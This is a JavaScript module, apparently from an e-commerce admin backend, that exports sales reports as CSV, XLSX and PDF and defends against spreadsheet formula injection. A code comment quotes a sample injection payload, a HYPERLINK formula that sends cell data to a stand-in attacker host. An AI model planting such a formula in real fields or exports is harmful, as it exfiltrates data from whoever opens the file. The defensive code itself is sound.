/**
 * Reports Exporter
 * ----------------
 * Turns the getReportsData() output into CSV, XLSX, or PDF binary payloads.
 * Supported types: 'orders' | 'manufacturers' | 'retailers' | 'cities' | 'summary'.
 *
 * SEC-107: Uses `exceljs` for XLSX writing (replacing the deprecated `xlsx`
 * package). exportXlsx is async because exceljs.writeBuffer() is async.
 */
import ExcelJS from 'exceljs'
import PDFDocument from 'pdfkit'

const currency = (n) => '₹' + Number(n || 0).toLocaleString('en-IN')

/* ---------------- Row shapes ---------------- */

function rowsFor(report, type) {
  const t = String(type || 'summary')
  if (t === 'manufacturers') {
    return {
      title: 'Manufacturer Performance',
      columns: ['Rank', 'Manufacturer', 'Code', 'Sub-orders', 'Items', 'Retailer Revenue (₹)', 'Payout (₹)', 'Commission (₹)'],
      rows: (report.topSellers || []).map((s, i) => [
        i + 1, s.name || '—', s.code || '', s.orders, s.items, s.retailerRevenue, s.payout, s.commission,
      ]),
    }
  }
  if (t === 'retailers') {
    return {
      title: 'Retailer Performance',
      columns: ['Rank', 'Retailer', 'Email', 'City', 'Orders', 'Items', 'Total Spend (₹)'],
      rows: (report.topRetailers || []).map((r, i) => [
        i + 1, r.name || '—', r.email || '', r.city || '—', r.orders, r.items, r.spend,
      ]),
    }
  }
  if (t === 'cities') {
    return {
      title: 'City-wise Orders',
      columns: ['Rank', 'City', 'State', 'Orders', 'GMV (₹)', 'Unique Retailers'],
      rows: (report.cities || []).map((c, i) => [
        i + 1, c.city, c.state || '—', c.orders, c.gmv, c.retailers,
      ]),
    }
  }
  if (t === 'orders') {
    return {
      title: 'Daily Orders',
      columns: ['Date', 'GMV (₹)'],
      rows: (report.trend || []).map((d) => [d.date, d.gmv]),
    }
  }
  // summary
  const t2 = report.totals || {}
  return {
    title: 'Platform Summary',
    columns: ['Metric', 'Value'],
    rows: [
      ['Window (days)',        report.windowDays],
      ['Total Orders',         t2.orders],
      ['Sub-orders',           t2.sellerOrders],
      ['Items Sold',           t2.items],
      ['GMV (₹)',              t2.gmv],
      ['Total Commission (₹)', t2.commission],
      ['Manufacturer Payout (₹)', t2.payout],
      ['GST Collected (₹)',    t2.gst],
      ['Platform Fee (₹)',     t2.platformFee],
      ['Handling Fee (₹)',     t2.handlingFee],
    ],
  }
}

/* ---------------- CSV ---------------- */

/**
 * SEC-006 defense: neutralise "formula injection" in exported spreadsheets.
 *
 * When Excel / Google Sheets opens a CSV or XLSX file, any cell that starts
 * with `= + - @ \t \r` is interpreted as a formula. A hostile retailer /
 * seller could set their business name to
 *   =HYPERLINK("http://evil.tld/?a="&A1,"Click here")
 * and pop shells or exfil data the moment an admin opens the exported report.
 *
 * We neutralise by prefixing such cells with a single apostrophe (Excel's
 * standard "escape as literal" convention).  Numbers/booleans/dates are
 * left alone.
 */
function neutralise(v) {
  if (typeof v === 'number' || typeof v === 'boolean' || v == null) return v
  const s = String(v)
  if (s.length === 0) return s
  const first = s[0]
  if (first === '=' || first === '+' || first === '-' || first === '@' || first === '\t' || first === '\r') {
    return `'${s}`
  }
  return s
}

export function exportCsv(report, type) {
  const { columns, rows } = rowsFor(report, type)
  const escape = (v) => {
    const s = String(neutralise(v) ?? '')
    return /[",\n]/.test(s) ? `"${s.replace(/"/g, '""')}"` : s
  }
  const lines = [columns.map(escape).join(',')]
  for (const r of rows) lines.push(r.map(escape).join(','))
  return {
    filename: `procur-${type}-${dateStamp()}.csv`,
    contentType: 'text/csv; charset=utf-8',
    body: lines.join('\n'),
  }
}

/* ---------------- XLSX ---------------- */

export async function exportXlsx(report, type) {
  const { title, columns, rows } = rowsFor(report, type)
  const wb = new ExcelJS.Workbook()
  wb.creator = 'Procur'
  wb.created = new Date()
  const ws = wb.addWorksheet(title.slice(0, 30))
  // Header row (bold + subtle fill)
  ws.addRow(columns)
  const headerRow = ws.getRow(1)
  headerRow.font = { bold: true, color: { argb: 'FFFFFFFF' } }
  headerRow.fill = { type: 'pattern', pattern: 'solid', fgColor: { argb: 'FF0F172A' } }
  headerRow.alignment = { vertical: 'middle', horizontal: 'left' }
  // SEC-006: neutralise every user-controlled cell before writing to the workbook.
  const safeRows = rows.map((r) => r.map(neutralise))
  safeRows.forEach((r) => ws.addRow(r))
  ws.columns = columns.map((c) => ({ width: Math.max(12, String(c).length + 2) }))
  const buffer = await wb.xlsx.writeBuffer()
  return {
    filename: `procur-${type}-${dateStamp()}.xlsx`,
    contentType: 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet',
    body: Buffer.from(buffer),
  }
}

/* ---------------- PDF ---------------- */

export function exportPdf(report, type) {
  return new Promise((resolve, reject) => {
    try {
      const { title, columns, rows } = rowsFor(report, type)
      const doc = new PDFDocument({ size: 'A4', layout: 'landscape', margin: 32 })
      const chunks = []
      doc.on('data', (c) => chunks.push(c))
      doc.on('end', () => resolve({
        filename: `procur-${type}-${dateStamp()}.pdf`,
        contentType: 'application/pdf',
        body: Buffer.concat(chunks),
      }))
      doc.on('error', reject)

      // Header
      doc.fillColor('#0f172a').fontSize(18).font('Helvetica-Bold').text('Procur — Admin Report', { continued: false })
      doc.moveDown(0.2)
      doc.fillColor('#475569').fontSize(11).font('Helvetica')
        .text(`${title} · Window: last ${report.windowDays} days · Generated: ${new Date().toLocaleString('en-IN')}`)
      doc.moveDown(0.6)

      // KPI band (only for non-summary)
      if (type !== 'summary') {
        const t = report.totals || {}
        const kpiText = `Orders: ${t.orders || 0}   ·   GMV: ${currency(t.gmv)}   ·   Commission: ${currency(t.commission)}   ·   Items: ${t.items || 0}`
        doc.fillColor('#0f172a').fontSize(10).font('Helvetica-Bold').text(kpiText)
        doc.moveDown(0.6)
      }

      // Table
      const startX = doc.page.margins.left
      const usableW = doc.page.width - doc.page.margins.left - doc.page.margins.right
      const colW = usableW / columns.length
      let y = doc.y

      const drawRow = (cells, isHeader) => {
        if (y > doc.page.height - 40) { doc.addPage(); y = doc.page.margins.top }
        const rowHeight = 22
        if (isHeader) {
          doc.rect(startX, y, usableW, rowHeight).fill('#0f172a')
          doc.fillColor('#ffffff').font('Helvetica-Bold').fontSize(9)
        } else {
          doc.rect(startX, y, usableW, rowHeight).stroke('#e2e8f0')
          doc.fillColor('#1e293b').font('Helvetica').fontSize(9)
        }
        cells.forEach((c, i) => {
          const val = typeof c === 'number' ? c.toLocaleString('en-IN') : String(c ?? '')
          doc.text(val, startX + i * colW + 6, y + 6, { width: colW - 12, ellipsis: true })
        })
        y += rowHeight
      }

      drawRow(columns, true)
      for (const r of rows) drawRow(r, false)

      // Footer
      doc.fontSize(8).fillColor('#94a3b8').font('Helvetica')
        .text('© Procur · Confidential', doc.page.margins.left, doc.page.height - 24)

      doc.end()
    } catch (e) { reject(e) }
  })
}

function dateStamp() {
  const d = new Date()
  const y = d.getUTCFullYear(), m = String(d.getUTCMonth() + 1).padStart(2, '0'), day = String(d.getUTCDate()).padStart(2, '0')
  const hh = String(d.getUTCHours()).padStart(2, '0'), mm = String(d.getUTCMinutes()).padStart(2, '0')
  return `${y}${m}${day}-${hh}${mm}`
}
